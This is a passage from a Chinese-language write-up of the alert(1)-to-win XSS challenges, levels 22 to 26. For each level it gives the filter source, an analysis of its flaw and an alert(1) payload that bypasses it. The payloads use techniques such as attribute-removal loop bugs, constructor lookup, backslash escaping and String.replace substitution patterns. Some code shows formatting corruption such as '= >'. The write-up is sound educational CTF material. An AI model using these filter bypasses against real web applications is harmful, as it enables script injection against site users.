            var name = n.attributes[i].name;
            if (name !== 'class') {
                n.removeAttribute(name);
            }
        }
    } [].map.call(div.querySelectorAll('*'), f);
    return div.innerHTML;
}
```

### 22.2 分析

题目直接给了提示`CVE-2016-4618`，但发现没啥用。
在这里，代码主要的问题出现在逻辑上，在`for`循环中，代码通过`n.attributes.length`来判断边界条件，但是`n.attributes.length`是动态变化的，如果存在多个属性，则最后一个属性是无法删除的，只要我们构造多个属性即可。

### 22.3 Payload

```javascript
<iframe t onload=alert(1)>
```

![](./images/25.webp)

## 23. Fruit 2

### 23.1 源码

```javascript
// CVE-2016-7650
function escape(s) {
    var div = document.implementation.createHTMLDocument().createElement('div');
    div.innerHTML = s;
    function f(n) {
        if (/script/i.test(n.tagName)) n.parentNode.removeChild(n);
        for (var i = 0; i < n.attributes.length; i++) {
            var name = n.attributes[i].name;
            if (name !== 'class') {
                n.removeAttribute(name);
            }
        }
    } [].map.call(div.querySelectorAll('*'), f);
    return div.innerHTML;
}
```

### 23.2 分析

提示依旧没啥用，而且代码较上一题区别不大，使用同一个`Payload`即可。

### 23.3 Payload

```javascript
<iframe t onload=alert(1)>
```

![](./images/26.webp)

## 24. Capitals

### 24.1 源码

```javascript
// submitted by msamuel
function escape(s) {
    var capitals = {
        "CA": {
            "AB": "Edmonton",
            "BC": "Victoria",
            "MB": "Winnipeg",
            // etc.
        },
        "US": {
            // Alabama changed its state capital.
            "AL": ((year) = >year < 1846 ? "Tuscaloosa": "Montgomery"),
            "AK": "Juneau",
            "AR": "Phoenix",
            // etc.
        },
    };

    function capitalOf(country, stateOrProvinceName, year) {
        var capital = capitals[country][stateOrProvinceName];
        if (typeof capital === 'function') {
            capital = capital(year);
        }
        return capital
    }

    var inputs = (s || "").split(/#/g);
    return '<b>' + capitalOf(inputs[0], inputs[1], inputs[2]) + '</b>';
}
```

### 24.2 分析

代码的逻辑很简单，我们要想执行`alert(1)`，需要满足`if (typeof capital === 'function')`，而`var capital = capitals[country][stateOrProvinceName];`，这里想到了我们前面做题用到的匿名函数。

![](./images/27.webp)

然后我们再用`</b>`闭合`b`标签，添加`<script>`标签来执行`alert(1)`。

### 24.3 Payload

```javascript
CA#constructor#</b><script>alert(1)</script>
```

![](./images/28.webp)

## 25. Entities

### 25.1 源码

```javascript
// submitted by securityMB
function escape(s) {
    function htmlentities(s) {
        return s.replace(/[&<>"']/g, c = >` & #$ {
            c.charCodeAt(0)
        };`)
    }
    s = htmlentities(s);
    return` < script >
    var obj = {};
    obj["${s}"] = "${s}"; < /script>`;
}
```

### 25.2 分析

代码对`&`、`<`、`>`、`"`、`'`进行了转义，后面返回值部分存在两个拼接点。借助转义符`\`和注释符来进行绕过，拼接代码执行。

### 25.3 Payload

```javascript
];alert(1)//\
```

![](./images/29.webp)

## 26. %level%

### 26.1 源码

```javascript
// submitted anonymously
function escape(s) {
    const userInput = JSON.stringify(s).replace(/[<]/g, '%lt').replace(/[>]/g, '%gt');
    const userTemplate = '<script>let some = %userData%</script>';
    return userTemplate.replace(/%userData%/, userInput);
}
```

### 26.2 分析

代码对输入的字符串使用`JSON.stringify`进行了处理，然后对`<`和`>`进行了编码。
在`replace`中，`userInput`是可控的，在这里用到了关于`String​.prototype​.replace()`的一个小`trick`。

> <https://developer.mozilla.org/zh-CN/docs/Web/JavaScript/Reference/Global_Objects/String/replace>

![](./images/30.webp)

我们可以通过`$'`来引入匹配的子串右边的内容`</script>`来闭合开头的`<script>`，然后使用`$\`来引入匹配的子串左边的内容`<script>let some =` ，这样就没有双引号来干扰了，直接使用调用`alert(1)`，然后注释掉后面的代码即可。

### 26.3 Payload

```javascript
$'$`alert(1)//
```

![](./images/31.webp)

## 参考链接

1. <https://cxliker.github.io/2018/01/29/XSS%E7%BB%83%E4%B9%A0-alf-nu-alert1-Write-ups/>
2. <https://github.com/masazumi-github/alert-1-to-win#a028>
3. <http://juniorprincewang.github.io/2018/10/14/alf-nu-alert1%E6%80%BB%E7%BB%93/>
